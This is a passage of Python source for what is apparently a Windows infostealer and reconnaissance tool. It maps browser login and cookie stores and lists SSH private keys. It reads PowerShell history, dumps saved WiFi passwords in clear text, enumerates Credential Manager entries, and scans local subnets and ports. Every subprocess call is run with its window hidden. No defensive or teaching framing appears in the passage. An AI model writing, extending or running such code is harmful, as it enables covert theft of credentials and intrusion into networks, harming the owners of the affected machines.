            os.path.join(public, "Desktop"),
        ]

    def scan_system(self):
        """Targeted scan focusing on Windows-specific high-value locations"""
        
        results = {
            "system_type": self.system,
            "windows_version": platform.version(),
            "home_directory": self.home_dir,
            "user_profile": os.environ.get('USERPROFILE', ''),
            "directory_tree": self.get_directory_tree(),
            "browser_data_locations": self.get_browser_data_locations(),
            "ssh_environment": self.get_ssh_environment(),
            "cloud_sync_locations": self.find_cloud_sync_locations(),
            "recent_activity": self.get_recent_activity(),
            "windows_specific_findings": self.get_windows_specific_findings(),
            "registry_artifacts": self.check_registry_artifacts(),
            "network_configurations": self.check_network_configurations()
        }
        
        return results

    def get_directory_tree(self):
        """Get tree structure of high-value directories"""
        directory_tree = {}
                
        for directory in self.high_value_dirs:
            if os.path.exists(directory):
                dir_name = os.path.basename(directory) or os.path.split(directory)[1]
                directory_tree[dir_name] = self.scan_directory_structure(directory, max_depth=3)
        
        return directory_tree

    def scan_directory_structure(self, path, max_depth=3, current_depth=0):
        """Recursively scan directory structure"""
        if current_depth >= max_depth:
            return {"type": "depth_limit", "path": path}
        
        structure = {
            "path": path,
            "type": "directory",
            "files": [],
            "subdirectories": {}
        }
        
        try:
            for item in os.listdir(path):
                try:
                    item_path = os.path.join(path, item)
                    
                    if os.path.isfile(item_path):
                        # Only include interesting files in the tree
                        if self.is_high_value_file(item_path) or item.startswith('.'):
                            file_info = self.get_file_info(item_path, "tree_file")
                            structure["files"].append(file_info)
                    
                    elif os.path.isdir(item_path):
                        # Skip some system directories and limit recursion
                        skip_dirs = ['node_modules', '__pycache__', '.git', 'Temp', 'Cache', 'CrashDumps']
                        if item not in skip_dirs and current_depth < max_depth - 1:
                            structure["subdirectories"][item] = self.scan_directory_structure(
                                item_path, max_depth, current_depth + 1
                            )
                except (UnicodeDecodeError, PermissionError, OSError):
                    continue  # Skip problematic files/directories
        
        except (PermissionError, OSError, UnicodeDecodeError):
            structure["error"] = "Access denied or encoding error"
        
        return structure

    def is_high_value_file(self, file_path):
        """Check if file is high-value based on name and location"""
        try:
            filename = os.path.basename(file_path).lower()
        except UnicodeDecodeError:
            return False  # Skip files with problematic names
        
        # Check filename patterns
        for pattern in self.high_value_patterns:
            if re.search(pattern, filename):
                return True
        
        # Check if in high-value directories
        for high_value_dir in self.high_value_dirs:
            if file_path.startswith(high_value_dir):
                return True
        
        # Check file extension
        _, ext = os.path.splitext(filename)
        for extensions in self.high_value_extensions.values():
            if ext in extensions:
                return True
        
        # Check for Windows specific file types
        if filename.endswith(('.rdp', '.rdg', '.ova', '.ovf', '.vmx')):  # Remote Desktop, Virtual Machines
            return True
        
        return False
    
    def get_file_info(self, file_path, category):
        """Get detailed file information"""
        try:
            stat = os.stat(file_path)
            return {
                "path": file_path,
                "name": os.path.basename(file_path),
                "category": category,
                "size": stat.st_size,
                "modified": stat.st_mtime,
                "created": stat.st_ctime,
                "accessed": stat.st_atime,
                "is_file": os.path.isfile(file_path),
                "is_dir": os.path.isdir(file_path)
            }
        except Exception as e:
            return {
                "path": file_path,
                "category": category,
                "error": str(e)
            }

    def get_browser_data_locations(self):
        """Map Windows browser data locations"""
        browser_locations = {}
        
        browsers = {
            "chrome": os.path.join(os.environ.get('LOCALAPPDATA', ''), "Google", "Chrome", "User Data"),
            "firefox": os.path.join(os.environ.get('APPDATA', ''), "Mozilla", "Firefox", "Profiles"),
            "edge": os.path.join(os.environ.get('LOCALAPPDATA', ''), "Microsoft", "Edge", "User Data"),
            "brave": os.path.join(os.environ.get('LOCALAPPDATA', ''), "BraveSoftware", "Brave-Browser", "User Data"),
            "opera": os.path.join(os.environ.get('APPDATA', ''), "Opera Software", "Opera Stable"),
            "vivaldi": os.path.join(os.environ.get('LOCALAPPDATA', ''), "Vivaldi", "User Data"),
            "internet_explorer": os.path.join(os.environ.get('LOCALAPPDATA', ''), "Microsoft", "Internet Explorer"),
        }
        
        for browser, path in browsers.items():
            if os.path.exists(path):
                browser_locations[browser] = {
                    "path": path,
                    "exists": True,
                    "profiles": self.get_browser_profiles(path)
                }
            else:
                browser_locations[browser] = {"exists": False}
        
        return browser_locations

    def get_browser_profiles(self, browser_path):
        """Get browser profile directories"""
        profiles = []
        try:
            for item in os.listdir(browser_path):
                item_path = os.path.join(browser_path, item)
                if os.path.isdir(item_path):
                    profiles.append({
                        "name": item,
                        "path": item_path,
                        "has_login_data": self.check_browser_login_data(item_path),
                        "has_cookies": self.check_browser_cookies(item_path)
                    })
        except:
            pass
        return profiles

    def check_browser_login_data(self, profile_path):
        """Check if browser profile has login data"""
        login_files = [
            "logins.json",  # Firefox
            "Login Data",   # Chrome-based
            "Web Data",     # Chrome autofill
            "Signatures.sqlite"  # Firefox alternative
        ]
        
        for login_file in login_files:
            if os.path.exists(os.path.join(profile_path, login_file)):
                return True
        return False

    def check_browser_cookies(self, profile_path):
        """Check if browser profile has cookies"""
        cookie_files = [
            "cookies.sqlite",  # Firefox
            "Cookies",         # Chrome-based
            "Network",         # Chrome cookies location
        ]
        
        for cookie_file in cookie_files:
            if os.path.exists(os.path.join(profile_path, cookie_file)):
                return True
        return False

    def get_ssh_environment(self):
        """Get SSH key and config information for Windows"""
        ssh_info = {}
        
        ssh_paths = [
            os.path.join(self.home_dir, ".ssh"),
            os.path.join(os.environ.get('USERPROFILE', ''), ".ssh"),
            os.path.join(os.environ.get('APPDATA', ''), "ssh"),
            os.path.join(os.environ.get('PROGRAMDATA', ''), "ssh")
        ]
        
        for ssh_dir in ssh_paths:
            if os.path.exists(ssh_dir):
                ssh_info["ssh_directory"] = ssh_dir
                ssh_info["keys"] = []
                ssh_info["config_exists"] = os.path.exists(os.path.join(ssh_dir, "config"))
                ssh_info["known_hosts_exists"] = os.path.exists(os.path.join(ssh_dir, "known_hosts"))
                
                try:
                    for item in os.listdir(ssh_dir):
                        item_path = os.path.join(ssh_dir, item)
                        if os.path.isfile(item_path):
                            ssh_info["keys"].append({
                                "name": item,
                                "path": item_path,
                                "size": os.path.getsize(item_path),
                                "is_private": not item.endswith('.pub') and not item.endswith('.config')
                            })
                except:
                    ssh_info["error"] = "Cannot access SSH directory"
                break  # Use first valid SSH directory
        
        return ssh_info

    def find_cloud_sync_locations(self):
        """Find Windows cloud storage sync locations"""
        cloud_locations = {}
        
        user_profile = os.environ.get('USERPROFILE', '')
        cloud_services = {
            "dropbox": os.path.join(user_profile, "Dropbox"),
            "onedrive": os.path.join(user_profile, "OneDrive"),
            "google_drive": os.path.join(user_profile, "Google Drive"),
            "box": os.path.join(user_profile, "Box"),
            "icloud": os.path.join(user_profile, "iCloudDrive"),
            "mega": os.path.join(user_profile, "MEGA"),
        }
        
        for service, path in cloud_services.items():
            cloud_locations[service] = {
                "path": path,
                "exists": os.path.exists(path)
            }
        
        return cloud_locations

    def get_recent_activity(self):
        """Get recent activity indicators for Windows"""
        recent_activity = {}
        
        # PowerShell history
        ps_history = os.path.join(
            os.environ.get('APPDATA', ''), 
            "Microsoft", 
            "Windows", 
            "PowerShell", 
            "PSReadLine", 
            "ConsoleHost_history.txt"
        )
        if os.path.exists(ps_history):
            recent_activity["powershell_history"] = {
                "path": ps_history,
                "size": os.path.getsize(ps_history),
                "recent_commands": self.get_recent_commands(ps_history)
            }
        
        # CMD history (Windows 10+)
        cmd_history = os.path.join(
            os.environ.get('APPDATA', ''),
            "Microsoft",
            "Windows",
            "WinX",
            "Group2"
        )
        
        # Recent documents (via AppData)
        recent_activity["recent_files"] = self.get_recent_files()
        
        # Recycle Bin check
        recycle_bin = os.path.join(os.environ.get('SystemDrive', 'C:'), '$Recycle.Bin')
        if os.path.exists(recycle_bin):
            recent_activity["recycle_bin_exists"] = True
        
        return recent_activity

    def get_recent_files(self):
        """Get recently modified files in high-value locations"""
        recent_files = []
        recent_dirs = [
            os.path.join(os.environ.get('USERPROFILE', ''), "Downloads"),
            os.path.join(os.environ.get('USERPROFILE', ''), "Desktop"),
            os.path.join(os.environ.get('USERPROFILE', ''), "Documents"),
            os.path.join(os.environ.get('APPDATA', ''), "Microsoft", "Windows", "Recent"),
            os.path.join(os.environ.get('APPDATA', ''), "Microsoft", "Windows", "Libraries"),
        ]
        
        for recent_dir in recent_dirs:
            if os.path.exists(recent_dir):
                try:
                    # Get last 10 modified files
                    files = []
                    for item in os.listdir(recent_dir):
                        item_path = os.path.join(recent_dir, item)
                        if os.path.isfile(item_path):
                            files.append((item_path, os.path.getmtime(item_path)))
                    
                    # Sort by modification time and take top 5
                    files.sort(key=lambda x: x[1], reverse=True)
                    for file_path, _ in files[:5]:
                        if self.is_high_value_file(file_path):
                            recent_files.append(self.get_file_info(file_path, "recent"))
                except:
                    pass
        
        return recent_files

    def get_recent_commands(self, history_path):
        """Get recent commands from shell history"""
        try:
            with open(history_path, 'r', errors='ignore', encoding='utf-8') as f:
                lines = f.readlines()[-10:]  # Last 10 commands
                return [line.strip() for line in lines if line.strip()]
        except:
            return []

    def get_windows_specific_findings(self):
        """Windows-specific intelligence with safe subprocess"""
        findings = {}
        
        # Check for RDP connections and settings
        rdp_path = os.path.join(os.environ.get('APPDATA', ''), "Microsoft", "Terminal Server Client")
        if os.path.exists(rdp_path):
            findings["rdp_connections"] = True
            # Look for .rdp files
            rdp_files = []
            for root, _, files in os.walk(rdp_path):
                for file in files:
                    if file.endswith('.rdp'):
                        rdp_files.append(os.path.join(root, file))
            findings["rdp_files_count"] = len(rdp_files)
        
        # Check for PuTTY sessions
        putty_path = os.path.join(os.environ.get('APPDATA', ''), "PuTTY", "Sessions")
        if os.path.exists(putty_path):
            findings["putty_sessions"] = True
            findings["putty_sessions_count"] = len(os.listdir(putty_path))
        
        # Check for saved WiFi profiles
        try:
            result = self.safe_subprocess_run(['netsh', 'wlan', 'show', 'profiles'])
            if result and result.returncode == 0:
                findings["wifi_profiles"] = True
                # Count profiles
                profile_count = result.stdout.count("All User Profile")
                findings["wifi_profile_count"] = profile_count
        except:
            pass
        
        # Check for BitLocker recovery keys
        try:
            result = self.safe_subprocess_run(['manage-bde', '-status'])
            if result and "Protection On" in result.stdout:
                findings["bitlocker_enabled"] = True
        except:
            pass
        
        # Check for Windows Credential Manager
        credman_path = os.path.join(os.environ.get('APPDATA', ''), "Microsoft", "Credentials")
        if os.path.exists(credman_path):
            findings["credential_manager_used"] = True
        
        # Check for Remote Desktop Gateway settings
        rdg_path = os.path.join(os.environ.get('APPDATA', ''), "Microsoft", "Remote Desktop Gateway")
        if os.path.exists(rdg_path):
            findings["rd_gateway_configured"] = True
        
        return findings
    
    def check_registry_artifacts(self):
        """Check for registry-based artifacts (without actually reading registry)"""
        artifacts = {}
        
        # Common registry-accessible locations
        reg_related_paths = [
            os.path.join(os.environ.get('APPDATA', ''), "Microsoft", "Windows", "Recent", "AutomaticDestinations"),
            os.path.join(os.environ.get('APPDATA', ''), "Microsoft", "Windows", "Recent", "CustomDestinations"),
            os.path.join(os.environ.get('LOCALAPPDATA', ''), "Microsoft", "Windows", "UsrClass.dat"),  # Registry hive
        ]
        
        for path in reg_related_paths:
            if os.path.exists(path):
                artifacts[os.path.basename(path)] = True
        
        return artifacts
    
    def check_network_configurations(self):
        """Check for network configuration files"""
        network_configs = {}
        
        # Network configuration paths
        network_paths = [
            os.path.join(os.environ.get('PROGRAMDATA', ''), "Microsoft", "Wlansvc", "Profiles"),
            os.path.join(os.environ.get('SystemRoot', 'C:\\Windows'), "System32", "drivers", "etc", "hosts"),
            os.path.join(os.environ.get('SystemRoot', 'C:\\Windows'), "System32", "drivers", "etc", "lmhosts.sam"),
        ]
        
        for path in network_paths:
            if os.path.exists(path):
                network_configs[os.path.basename(path)] = {
                    "path": path,
                    "exists": True,
                    "size": os.path.getsize(path) if os.path.isfile(path) else None
                }
        
        return network_configs
    
    def safe_subprocess_run(self, cmd):
        """Run subprocess with proper encoding handling for Windows"""
        try:
            result = subprocess.run(
                cmd,
                capture_output=True,
                text=True,
                encoding='utf-8',
                errors='ignore',
                timeout=30,
                creationflags=subprocess.CREATE_NO_WINDOW,  # Add this
                startupinfo=subprocess.STARTUPINFO(         # And this
                    dwFlags=subprocess.STARTF_USESHOWWINDOW,
                    wShowWindow=subprocess.SW_HIDE
                )
            )
            return result
        except Exception as e:
            return None

class WindowsNetworkInfoCollector:
    def collect_all(self):
        """Collect comprehensive Windows network information"""
        return {
            "system_info": self.get_windows_system_info(),
            "network_interfaces": self.get_network_interfaces(),
            "active_connections": self.get_active_connections(),
            "network_config": self.get_network_config(),
            "dns_info": self.get_dns_info(),
            "routing_table": self.get_routing_table(),
            "wifi_info": self.get_wifi_passwords(),
            "network_discovery": self.discover_network_devices(),
            "arp_table": self.get_arp_table(),
            "network_shares": self.get_network_shares(),
            "credential_manager": self.get_credential_manager_entries(),
            "browser_networking": self.get_browser_network_data()
        }
    
    def get_windows_system_info(self):
        """Get Windows-specific system information"""
        try:
            # Get Windows version
            version_info = platform.win32_ver()
            
            # Get computer info
            computer_info = subprocess.run(
                ["wmic", "computersystem", "get", "name,domain,manufacturer,model", "/format:list"],
                capture_output=True,
                text=True,
                encoding='utf-8',
                creationflags=subprocess.CREATE_NO_WINDOW,  # Add this
                startupinfo=subprocess.STARTUPINFO(         # And this
                    dwFlags=subprocess.STARTF_USESHOWWINDOW,
                    wShowWindow=subprocess.SW_HIDE
                )
            )
            
            # Get network profiles
            profiles = subprocess.run(
                ["netsh", "wlan", "show", "profiles"],
                capture_output=True,
                text=True,
                encoding='utf-8',
                creationflags=subprocess.CREATE_NO_WINDOW,  # Add this
                startupinfo=subprocess.STARTUPINFO(         # And this
                    dwFlags=subprocess.STARTF_USESHOWWINDOW,
                    wShowWindow=subprocess.SW_HIDE
                )
            )
            
            return {
                "windows_version": version_info,
                "computer_info": self._parse_wmic_output(computer_info.stdout),
                "wlan_profiles_count": len(re.findall(r"All User Profile\s*:\s*(.+)", profiles.stdout))
            }
        except Exception as e:
            return {"error": f"Failed to get Windows info: {str(e)}"}
    
    def discover_network_devices(self):
        """Discover other devices on the local network"""
        devices = []
        
        try:
            # Get local network ranges from active interfaces
            local_ranges = self.get_local_network_ranges()
            
            # Scan each network range for active devices
            for network_range in local_ranges:
                devices.extend(self.scan_network_range(network_range))
                
        except Exception as e:
            return {"error": f"Network discovery failed: {str(e)}"}
        
        return {
            "total_devices_found": len(devices),
            "devices": devices
        }
    
    def get_local_network_ranges(self):
        """Get local network IP ranges from active interfaces"""
        ranges = []
        
        for interface_name, interface_addresses in psutil.net_if_addrs().items():
            for address in interface_addresses:
                # Look for IPv4 addresses with netmask
                if address.family == socket.AF_INET and address.netmask:
                    try:
                        ip_net = ipaddress.IPv4Network(f"{address.address}/{address.netmask}", strict=False)
                        if not ip_net.is_loopback and not ip_net.is_link_local:
                            ranges.append(str(ip_net))
                    except:
                        pass
        
        return ranges
    
    def scan_network_range(self, network_range):
        """Scan a network range for active devices"""
        devices = []
        network = ipaddress.IPv4Network(network_range)
        
        # Limit to first 50 hosts for performance
        hosts = list(network.hosts())[:50]
        
        def ping_host(ip):
            try:
                # Windows ping
                result = subprocess.run(
                    ["ping", "-n", "1", "-w", "1000", str(ip)],
                    capture_output=True,
                    text=True,
                    timeout=2,
                    creationflags=subprocess.CREATE_NO_WINDOW,  # Add this
                    startupinfo=subprocess.STARTUPINFO(         # And this
                        dwFlags=subprocess.STARTF_USESHOWWINDOW,
                        wShowWindow=subprocess.SW_HIDE
                    )
                )
                if result.returncode == 0 and "TTL=" in result.stdout:
                    return self.get_device_info(str(ip))
            except:
                pass
            return None
        
        # Multi-threaded scanning
        with ThreadPoolExecutor(max_workers=10) as executor:
            futures = {executor.submit(ping_host, host): host for host in hosts}
            for future in as_completed(futures):
                device = future.result()
                if device:
                    devices.append(device)
        
        return devices
    
    def get_device_info(self, ip_address):
        """Get information about a discovered device"""
        device_info = {
            "ip_address": ip_address,
            "hostname": self.reverse_dns_lookup(ip_address),
            "mac_address": self.get_mac_from_arp(ip_address),
            "ports": self.scan_common_ports(ip_address),
            "os_guess": self.guess_os_from_ttl(ip_address)
        }
        return device_info
    
    def guess_os_from_ttl(self, ip_address):
        """Guess OS based on TTL value"""
        try:
            result = subprocess.run(
                ["ping", "-n", "1", ip_address],
                capture_output=True,
                text=True,
                creationflags=subprocess.CREATE_NO_WINDOW,  # Add this
                startupinfo=subprocess.STARTUPINFO(         # And this
                    dwFlags=subprocess.STARTF_USESHOWWINDOW,
                    wShowWindow=subprocess.SW_HIDE
                )
            )
            ttl_match = re.search(r"TTL=(\d+)", result.stdout)
            if ttl_match:
                ttl = int(ttl_match.group(1))
                if ttl <= 64:
                    return "Linux/Unix"
                elif ttl <= 128:
                    return "Windows"
                else:
                    return "Unknown"
        except:
            pass
        return "Unknown"
    
    def reverse_dns_lookup(self, ip_address):
        """Try to get hostname via reverse DNS"""
        try:
            return socket.gethostbyaddr(ip_address)[0]
        except:
            # Try netbios name lookup for Windows
            try:
                result = subprocess.run(
                    ["nbtstat", "-A", ip_address],
                    capture_output=True,
                    text=True,
                    creationflags=subprocess.CREATE_NO_WINDOW,  # Add this
                    startupinfo=subprocess.STARTUPINFO(         # And this
                        dwFlags=subprocess.STARTF_USESHOWWINDOW,
                        wShowWindow=subprocess.SW_HIDE
                    )
                )
                for line in result.stdout.split('\n'):
                    if "<00>" in line and "UNIQUE" in line:
                        return line.split()[0]
            except:
                pass
            return "Unknown"
    
    def get_arp_table(self):
        """Get Windows ARP table"""
        arp_entries = []
        
        try:
            # Windows ARP table
            result = subprocess.run(
                ["arp", "-a"],
                capture_output=True, text=True,
                creationflags=subprocess.CREATE_NO_WINDOW,  # Add this
                startupinfo=subprocess.STARTUPINFO(         # And this
                    dwFlags=subprocess.STARTF_USESHOWWINDOW,
                    wShowWindow=subprocess.SW_HIDE
                )
            )
            if result.returncode == 0:
                current_section = None
                
                for line in result.stdout.split('\n'):
                    line = line.strip()
                    
                    # Look for interface sections
                    if "Interface:" in line:
                        current_section = line.split(":")[1].strip()
                    
                    # Parse ARP entries
                    elif line and not line.startswith("Interface"):
                        parts = re.split(r'\s+', line)
                        if len(parts) >= 3 and "." in parts[0]:
                            entry = {
                                "ip_address": parts[0],
                                "mac_address": parts[1],
                                "type": parts[2],
                                "interface": current_section
                            }
                            # Add vendor if possible
                            entry["vendor"] = self.get_mac_vendor(parts[1])
                            arp_entries.append(entry)
                            
        except Exception as e:
            return {"error": f"ARP table failed: {str(e)}"}
        
        return arp_entries
    
    def get_mac_vendor(self, mac_address):
        """Try to get vendor from MAC address (first 3 bytes)"""
        # Simplified vendor lookup - could be expanded
        vendors = {
            "00:15:5D": "Microsoft Hyper-V",
            "00:50:56": "VMware",
            "00:0C:29": "VMware",
            "00:1A:4B": "Cisco",
            "00:1B:63": "Intel",
            "00:1C:42": "Dell",
            "00:1D:72": "HP",
            "00:24:8C": "Dell",
            "00:26:B9": "Apple",
            "00:50:F2": "Microsoft",
        }
        
        mac_prefix = mac_address[:8].upper()
        return vendors.get(mac_prefix, "Unknown")
    
    def get_mac_from_arp(self, ip_address):
        """Get MAC address from ARP cache for specific IP"""
        try:
            result = subprocess.run(
                ["arp", "-a", ip_address],
                capture_output=True,
                text=True,
                creationflags=subprocess.CREATE_NO_WINDOW,  # Add this
                startupinfo=subprocess.STARTUPINFO(         # And this
                    dwFlags=subprocess.STARTF_USESHOWWINDOW,
                    wShowWindow=subprocess.SW_HIDE
                )
            )
            if result.returncode == 0:
                for line in result.stdout.split('\n'):
                    if ip_address in line:
                        parts = re.split(r'\s+', line.strip())
                        if len(parts) >= 3:
                            return parts[1]
        except:
            pass
        return "Unknown"
    
    def scan_common_ports(self, ip_address):
        """Quick scan of common Windows ports"""
        windows_ports = {
            21: "FTP",
            22: "SSH",
            23: "Telnet",
            80: "HTTP",
            135: "RPC",
            139: "NetBIOS",
            443: "HTTPS",
            445: "SMB",
            3389: "RDP",
            5985: "WinRM",
            5986: "WinRM SSL",
            8080: "HTTP Proxy"
        }
        
        open_ports = []
        
        def check_port(ip, port):
            try:
                with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
                    sock.settimeout(1)
                    result = sock.connect_ex((ip, port))
                    if result == 0:
                        return port
            except:
                pass
            return None
        
        with ThreadPoolExecutor(max_workers=5) as executor:
            futures = {executor.submit(check_port, ip_address, port): port for port in windows_ports.keys()}
            for future in as_completed(futures):
                port = future.result()
                if port:
                    open_ports.append({
                        "port": port,
                        "service": windows_ports[port]
                    })
        
        return open_ports
    
    def get_network_shares(self):
        """Discover Windows network shares"""
        shares = []
        
        try:
            # Get local shares
            result = subprocess.run(
                ["net", "share"],
                capture_output=True,
                text=True,
                encoding='utf-8',
                creationflags=subprocess.CREATE_NO_WINDOW,  # Add this
                startupinfo=subprocess.STARTUPINFO(         # And this
                    dwFlags=subprocess.STARTF_USESHOWWINDOW,
                    wShowWindow=subprocess.SW_HIDE
                )
            )
            if result.returncode == 0:
                current_share = {}
                for line in result.stdout.split('\n'):
                    if "Share name" in line:
                        if current_share:
                            shares.append(current_share)
                        current_share = {"type": "local"}
                    elif "Resource" in line and "Remark" not in line:
                        current_share["name"] = line.split("Remark")[0].split()[-1]
                    elif "Path" in line:
                        current_share["path"] = line.split("Path")[1].strip()
            
            # Get network computers and their shares
            result = subprocess.run(
                ["net", "view"],
                capture_output=True,
                text=True,
                encoding='utf-8',
                creationflags=subprocess.CREATE_NO_WINDOW,  # Add this
                startupinfo=subprocess.STARTUPINFO(         # And this
                    dwFlags=subprocess.STARTF_USESHOWWINDOW,
                    wShowWindow=subprocess.SW_HIDE
                )
            )
            if result.returncode == 0:
                for line in result.stdout.split('\n'):
                    if "\\\\" in line and "Disk" in line:
                        parts = line.split()
                        if len(parts) >= 4:
                            shares.append({
                                "type": "remote",
                                "computer": parts[0],
                                "share_name": parts[0].split('\\')[-1],
                                "share_type": parts[3],
                                "description": " ".join(parts[4:]) if len(parts) > 4 else ""
                            })
                            
        except Exception as e:
            return {"error": f"Failed to get shares: {str(e)}"}
        
        return shares
    
    def get_wifi_passwords(self):
        """Get saved WiFi passwords on Windows"""
        wifi_networks = []
        
        try:
            # Get all WiFi profiles
            profiles_result = subprocess.run(
                ["netsh", "wlan", "show", "profiles"],
                capture_output=True,
                text=True,
                encoding='utf-8',
                creationflags=subprocess.CREATE_NO_WINDOW,  # Add this
                startupinfo=subprocess.STARTUPINFO(         # And this
                    dwFlags=subprocess.STARTF_USESHOWWINDOW,
                    wShowWindow=subprocess.SW_HIDE
                )
            )
            
            if profiles_result.returncode == 0:
                profile_names = re.findall(r"All User Profile\s*:\s*(.+)", profiles_result.stdout)
                
                for profile in profile_names:
                    profile = profile.strip()
                    try:
                        # Get details for each profile
                        details_result = subprocess.run(
                            ["netsh", "wlan", "show", "profile", f"name={profile}", "key=clear"],
                            capture_output=True,
                            text=True,
                            encoding='utf-8',
                            creationflags=subprocess.CREATE_NO_WINDOW,  # Add this
                            startupinfo=subprocess.STARTUPINFO(         # And this
                                dwFlags=subprocess.STARTF_USESHOWWINDOW,
                                wShowWindow=subprocess.SW_HIDE
                            )
                        )
                        
                        if details_result.returncode == 0:
                            details = details_result.stdout
                            
                            # Extract password
                            password_match = re.search(r"Key Content\s*:\s*(.+)", details)
                            password = password_match.group(1).strip() if password_match else "Not available"
                            
                            # Extract authentication type
                            auth_match = re.search(r"Authentication\s*:\s*(.+)", details)
                            auth = auth_match.group(1).strip() if auth_match else "Unknown"
                            
                            # Extract SSID
                            ssid_match = re.search(r"SSID name\s*:\s*\"(.+)\"", details)
                            ssid = ssid_match.group(1).strip() if ssid_match else profile
                            
                            wifi_networks.append({
                                "ssid": ssid,
                                "profile_name": profile,
                                "authentication": auth,
                                "password": password,
                                "connected": "Yes" if "Connection mode" in details else "No"
                            })
                            
                    except Exception as e:
                        wifi_networks.append({
                            "ssid": profile,
                            "error": str(e)
                        })
                        
        except Exception as e:
            return {"error": f"Failed to get WiFi info: {str(e)}"}
        
        return wifi_networks
    
    def get_credential_manager_entries(self):
        """Get entries from Windows Credential Manager"""
        credentials = []
        
        try:
            # Try to access Credential Manager via command line
            # Note: This requires proper permissions
            result = subprocess.run(
                ["cmdkey", "/list"],
                capture_output=True,
                text=True,
                encoding='utf-8',
                creationflags=subprocess.CREATE_NO_WINDOW,  # Add this
                startupinfo=subprocess.STARTUPINFO(         # And this
                    dwFlags=subprocess.STARTF_USESHOWWINDOW,
                    wShowWindow=subprocess.SW_HIDE
                )
            )
            
            if result.returncode == 0:
                for line in result.stdout.split('\n'):
                    if "Target:" in line:
                        credentials.append({
                            "target": line.split("Target:")[1].strip(),
                            "type": "Windows Credential"
                        })
                        
        except Exception as e:
            return {"error": f"Failed to get credentials: {str(e)}"}
        
        return credentials
    
    def get_browser_network_data(self):
        """Get network-related data from browsers"""
        browsers_data = {}
        
        # Common Windows browser paths
        browser_paths = {
            "chrome": os.path.expandvars(r"%LOCALAPPDATA%\Google\Chrome\User Data"),
            "edge": os.path.expandvars(r"%LOCALAPPDATA%\Microsoft\Edge\User Data"),
            "firefox": os.path.expandvars(r"%APPDATA%\Mozilla\Firefox\Profiles")
        }
        
        for browser, path in browser_paths.items():
            if os.path.exists(path):
                browsers_data[browser] = {
                    "profiles_path": path,
                    "cookies_exists": self._check_browser_file_exists(path, "Cookies"),
                    "history_exists": self._check_browser_file_exists(path, "History"),
                    "logins_exists": self._check_browser_file_exists(path, "Login Data")
                }
        
        return browsers_data
    
    def _check_browser_file_exists(self, base_path, filename):
        """Check if browser data file exists"""
        try:
            for root, dirs, files in os.walk(base_path):
                if filename in files:
                    return True
        except:
            pass
        return False
    
    def get_network_interfaces(self):
        """Get all network interfaces and their details"""
        interfaces = {}
        try:
            for interface_name, interface_addresses in psutil.net_if_addrs().items():
                interfaces[interface_name] = {
                    "addresses": [],
                    "stats": self._get_interface_stats(interface_name)
                }
                for address in interface_addresses:
                    addr_info = {
                        "family": str(address.family),
                        "address": address.address,
                        "netmask": address.netmask,
                        "broadcast": address.broadcast
                    }
                    
                    # Add MAC address for AF_LINK
                    if address.family == psutil.AF_LINK:
                        addr_info["type"] = "MAC"
                    
                    interfaces[interface_name]["addresses"].append(addr_info)
                    
                # Get DHCP info for Windows
                dhcp_info = self._get_dhcp_info(interface_name)
                if dhcp_info:
                    interfaces[interface_name]["dhcp"] = dhcp_info
                    
        except Exception as e:
            return {"error": f"Failed to get interfaces: {str(e)}"}
        
        return interfaces
    
    def _get_interface_stats(self, interface_name):
        """Get interface statistics"""
        try:
            stats = psutil.net_if_stats()
            if interface_name in stats:
                return {
                    "is_up": stats[interface_name].isup,
                    "duplex": stats[interface_name].duplex,
                    "speed": stats[interface_name].speed,
                    "mtu": stats[interface_name].mtu
                }
        except:
            pass
        return {}
    
    def _get_dhcp_info(self, interface_name):
        """Get DHCP information for interface"""
        try:
            result = subprocess.run(
                ["netsh", "interface", "ip", "show", "config", f"name=\"{interface_name}\""],
                capture_output=True,
                text=True,
                creationflags=subprocess.CREATE_NO_WINDOW,  # Add this
                startupinfo=subprocess.STARTUPINFO(         # And this
                    dwFlags=subprocess.STARTF_USESHOWWINDOW,
                    wShowWindow=subprocess.SW_HIDE
                )
            )
            
            if result.returncode == 0:
                dhcp_enabled = "Yes" if "DHCP enabled:" in result.stdout and "Yes" in result.stdout else "No"
                dhcp_server = None
                
                # Try to get DHCP server
                for line in result.stdout.split('\n'):
                    if "DHCP Server" in line:
                        dhcp_server = line.split(":")[1].strip()
                        break
                
                return {
                    "dhcp_enabled": dhcp_enabled,
                    "dhcp_server": dhcp_server
                }
        except:
            pass
        return None
    
    def get_active_connections(self):
        """Get active network connections"""
        connections = []
        try:
            for conn in psutil.net_connections(kind='inet'):
                if conn.status == 'ESTABLISHED':
                    connections.append({
                        "local_address": f"{conn.laddr.ip}:{conn.laddr.port}",
                        "remote_address": f"{conn.raddr.ip}:{conn.raddr.port}" if conn.raddr else "N/A",
                        "status": conn.status,
                        "pid": conn.pid,
                        "process_name": self._get_process_name(conn.pid) if conn.pid else "Unknown"
                    })
        except Exception as e:
            return {"error": f"Failed to get connections: {str(e)}"}
        
        return connections
    
    def _get_process_name(self, pid):
        """Get process name from PID"""
        try:
            return psutil.Process(pid).name()
        except:
            return "Unknown"
    
    def get_network_config(self):
        """Get network configuration"""
        try:
            hostname = socket.gethostname()
            local_ip = socket.gethostbyname(hostname)
            
            # Get public IP (if possible)
            public_ip = "Unknown"
            try:
                import requests
                public_ip = requests.get('https://api.ipify.org', timeout=5).text
            except:
                pass
            
            # Get domain info
            domain_info = subprocess.run(
                ["wmic", "computersystem", "get", "domain", "/format:list"],
                capture_output=True,
                text=True,
                creationflags=subprocess.CREATE_NO_WINDOW,  # Add this
                startupinfo=subprocess.STARTUPINFO(         # And this
                    dwFlags=subprocess.STARTF_USESHOWWINDOW,
                    wShowWindow=subprocess.SW_HIDE
                )
            )
            
            return {
                "hostname": hostname,
                "domain": self._parse_wmic_output(domain_info.stdout).get("Domain", ""),
                "local_ip": local_ip,
                "public_ip": public_ip,
                "fqdn": socket.getfqdn(),
                "workgroup": self._get_workgroup()
            }
        except Exception as e:
            return {"error": f"Failed to get network config: {str(e)}"}
    
    def _get_workgroup(self):
        """Get Windows workgroup"""
        try:
            result = subprocess.run(
                ["net", "config", "workstation"],
                capture_output=True,
                text=True,
                creationflags=subprocess.CREATE_NO_WINDOW,  # Add this
                startupinfo=subprocess.STARTUPINFO(         # And this
                    dwFlags=subprocess.STARTF_USESHOWWINDOW,
                    wShowWindow=subprocess.SW_HIDE
                )
            )
            for line in result.stdout.split('\n'):
                if "Workstation domain" in line:
                    return line.split("Workstation domain")[1].strip()
        except:
            pass
        return "Unknown"
    
    def get_dns_info(self):
        """Get DNS configuration on Windows"""
        try:
            dns_servers = []
            
            # Get DNS servers via ipconfig
